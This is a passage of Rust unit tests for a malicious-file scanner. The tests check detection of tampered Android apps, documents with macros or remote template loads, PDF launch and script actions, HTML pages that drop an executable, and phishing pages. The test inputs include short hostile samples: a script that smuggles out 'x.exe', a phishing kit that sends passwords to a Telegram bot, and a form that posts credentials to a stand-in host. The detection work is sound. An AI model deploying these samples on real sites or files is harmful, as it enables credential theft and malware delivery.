            look(FileKind::AndroidApp, &app).powers
        };
        assert_eq!(
            powers("android.permission.BIND_NOTIFICATION_LISTENER_SERVICE"),
            [Power::ReadsNotifications]
        );
        assert_eq!(powers("android.permission.NFC"), [Power::ReadsCards]);
    }

    #[test]
    fn apps_packed_to_dodge_scanners_are_flagged() {
        let app = zipped(&[("AndroidManifest.xml", &manifest("org.example.app", &[]))]);
        assert!(look(FileKind::AndroidApp, &app).signals.is_empty());
        let mut odd = app.clone();
        let central = odd.windows(4).position(|w| w == b"PK\x01\x02").unwrap();
        for at in [8, central + 10] {
            odd[at..at + 2].copy_from_slice(&0x1234u16.to_le_bytes());
        }
        assert_eq!(
            look(FileKind::AndroidApp, &odd).signals,
            [Signal::TamperedApp]
        );
        let mut odd = manifest("org.example.app", &["android.permission.READ_SMS"]);
        odd[0] = 0;
        let inside = look(
            FileKind::AndroidApp,
            &zipped(&[("AndroidManifest.xml", &odd)]),
        );
        assert_eq!(inside.package.as_deref(), Some("org.example.app"));
        let reads_sms = Signal::AppPower(Power::ReadsSms);
        assert_eq!(inside.signals, [reads_sms, Signal::TamperedApp]);
    }

    #[test]
    fn documents_that_load_something_when_opened_are_flagged() {
        let docx = |rels: &str| {
            zipped(&[
                ("[Content_Types].xml", b"<Types/>".as_slice()),
                ("word/_rels/settings.xml.rels", rels.as_bytes()),
            ])
        };
        let relation = |kind: &str, target: &str| {
            format!(
                r#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{target}" TargetMode="External"/></Relationships>"#
            )
        };
        for kind in ["attachedTemplate", "oleObject"] {
            let bytes = docx(&relation(kind, "https://evil.example/a.dotm"));
            assert_eq!(
                look(FileKind::Document, &bytes).signals,
                [Signal::LoadsOnOpen],
                "{kind}"
            );
        }
        for (kind, target) in [
            ("hyperlink", "https://example.com/"),
            ("attachedTemplate", "file:///C:/Templates/Normal.dotm"),
        ] {
            let bytes = docx(&relation(kind, target));
            assert!(
                look(FileKind::Document, &bytes).signals.is_empty(),
                "{kind}"
            );
        }
        assert_eq!(
            look(
                FileKind::Document,
                br"{\rtf1{\object\objemb\objupdate{\*\objdata 01}}}"
            )
            .signals,
            [Signal::LoadsOnOpen]
        );
        assert!(
            look(FileKind::Document, br"{\rtf1 hello}")
                .signals
                .is_empty()
        );
    }

    #[test]
    fn pages_with_a_file_hidden_inside_are_flagged() {
        let page = br#"<script>const d=atob("TVqQAAMAAAAEAAAA//8AALgAAAAAAAAA");
            const b=new Blob([d]);a.href=URL.createObjectURL(b);a.download="x.exe";a.click()</script>"#;
        assert_eq!(look(FileKind::WebPage, page).signals, [Signal::DropsFile]);
        let export = br#"<script>const b=new Blob([csv]);a.href=URL.createObjectURL(b)</script>
            <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAUA">"#;
        assert!(look(FileKind::WebPage, export).signals.is_empty());
    }

    #[test]
    fn documents_with_macros_are_flagged() {
        let docm = zipped(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/vbaProject.bin", b"x"),
        ]);
        assert_eq!(
            look(FileKind::Document, &docm).signals,
            [Signal::MacroDocument]
        );
        let docx = zipped(&[
            ("[Content_Types].xml", b"<Types/>"),
            ("word/document.xml", b"x"),
        ]);
        assert!(look(FileKind::Document, &docx).signals.is_empty());
        let mut xls = OLE.to_vec();
        xls.extend("_VBA_PROJECT".encode_utf16().flat_map(u16::to_le_bytes));
        assert_eq!(
            look(FileKind::Document, &xls).signals,
            [Signal::MacroDocument]
        );
    }

    #[test]
    fn pdf_actions_and_links_are_found_even_when_compressed() {
        let mut compressed = Vec::new();
        let mut encoder =
            flate2::write::ZlibEncoder::new(&mut compressed, flate2::Compression::default());
        encoder
            .write_all(b"<< /S /JavaScript /JS (app.alert(1)) >> << /URI (https://aba-verify.top/login) >>")
            .unwrap();
        encoder.finish().unwrap();
        let mut pdf = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /L#61unch >> >> endobj\n2 0 obj << /Length 9 /Filter /FlateDecode >> stream\n".to_vec();
        pdf.extend(compressed);
        pdf.extend(b"\nendstream endobj");
        let inside = look(FileKind::Pdf, &pdf);
        assert_eq!(inside.signals, [Signal::PdfLaunch, Signal::PdfScript]);
        assert_eq!(inside.links[0].host_str(), Some("aba-verify.top"));

        let embedded = b"%PDF-1.7 << /Type /EmbeddedFile >> << /F (invoice.exe) >>";
        assert_eq!(
            look(FileKind::Pdf, embedded).signals,
            [Signal::ProgramInArchive]
        );
        let plain = b"%PDF-1.7 << /URI (https://www.ababank.com/) >>";
        assert!(look(FileKind::Pdf, plain).signals.is_empty());
    }

    #[test]
    fn phishing_pages_that_send_passwords_away_are_caught() {
        let kit = br#"<html><title>ABA Bank</title><form><input type="password"></form>
            <script>fetch("https://api.telegram.org/bot123:abc/sendMessage")</script>"#;
        let inside = look(FileKind::WebPage, kit);
        assert!(inside.signals.contains(&Signal::SendsToAttacker));
        assert!(inside.signals.contains(&Signal::BrandClaim("ABA")));

        let posting = br#"<form action="https://login-aba.example/p"><input type=password></form>"#;
        let inside = look(FileKind::WebPage, posting);
        assert!(inside.signals.contains(&Signal::SendsToAttacker));
        assert_eq!(inside.links[0].host_str(), Some("login-aba.example"));

        let receipt = b"<html><title>Receipt</title><p>Thank you</p></html>";
        assert!(look(FileKind::WebPage, receipt).signals.is_empty());

        let zipped_kit = zipped(&[("posts.csv", b"id"), ("login/index.html", kit)]);
        assert!(
            look(FileKind::Archive, &zipped_kit)
                .signals
                .contains(&Signal::SendsToAttacker)
        );
        let export = zipped(&[("posts/1.post.html", receipt)]);
        assert!(look(FileKind::Archive, &export).signals.is_empty());

        let saved = br#"<title>ABA Bank</title><form action="https://ebank.ababank.com/login"><input type="password"></form>"#;
        assert!(
            !look(FileKind::WebPage, saved)
                .signals
                .contains(&Signal::SendsToAttacker)
        );
    }

    #[test]
    fn a_file_stuffed_with_links_is_read_only_until_there_are_enough() {
        let links = |domain: &str, count: usize| {
            let link = |index| format!("https://site{index}.{domain}/");
            (0..count).map(link).collect::<Vec<_>>()
        };
        let mut pdf = b"%PDF-1.7\n".to_vec();
        for link in links("example", 200_000) {
            pdf.extend(format!("<< /URI ({link}) >>\n").as_bytes());
        }
        assert_eq!(look(FileKind::Pdf, &pdf).links.len(), MAX_LINKS);

        for (domain, enough) in [("example", MAX_LINKS), ("web.app", MAX_LINK_HOSTS)] {
            let mut read = 0;
            let links = links(domain, 1_000);
            let urls = links.iter().filter_map(|link| link::parse_http_url(link));
            assert_eq!(pick_links(urls.inspect(|_| read += 1)).len(), MAX_LINKS);
            assert_eq!(read, enough, "{domain}");
        }
    }

    #[test]
    fn long_package_names_are_cut() {
        let name = "a".repeat(5_000);
        let app = zipped(&[("AndroidManifest.xml", &manifest(&name, &[]))]);
        assert_eq!(
            look(FileKind::AndroidApp, &app)
                .package
                .map(|name| name.len()),
            Some(100)
        );
    }

    #[test]
    fn string_pools_pointing_at_one_long_string_stay_small() {
        let count = MAX_STRINGS as u32;
        let header = 28usize;
        let start = header + 4 * count as usize;
        let mut pool = Vec::new();
        pool.extend_from_slice(&STRING_POOL.to_le_bytes());
        pool.extend_from_slice(&(header as u16).to_le_bytes());
        pool.extend_from_slice(&[0; 4]);
        pool.extend_from_slice(&count.to_le_bytes());
        pool.extend_from_slice(&[0; 4]);
        pool.extend_from_slice(&0u32.to_le_bytes());
        pool.extend_from_slice(&(start as u32).to_le_bytes());
        pool.extend_from_slice(&[0; 4]);
        (0..count).for_each(|_| pool.extend_from_slice(&0u32.to_le_bytes()));
        pool.extend_from_slice(&0x7fffu16.to_le_bytes());
        (0..0x7fff).for_each(|_| {
            pool.extend_from_slice(&"ក".encode_utf16().next().unwrap().to_le_bytes())
        });
        let strings = strings(&pool);
        assert!(strings.iter().all(|string| string.chars().count() <= 512));
        assert!(strings.iter().map(String::len).sum::<usize>() <= 2 * 1024 * 1024);
    }
}
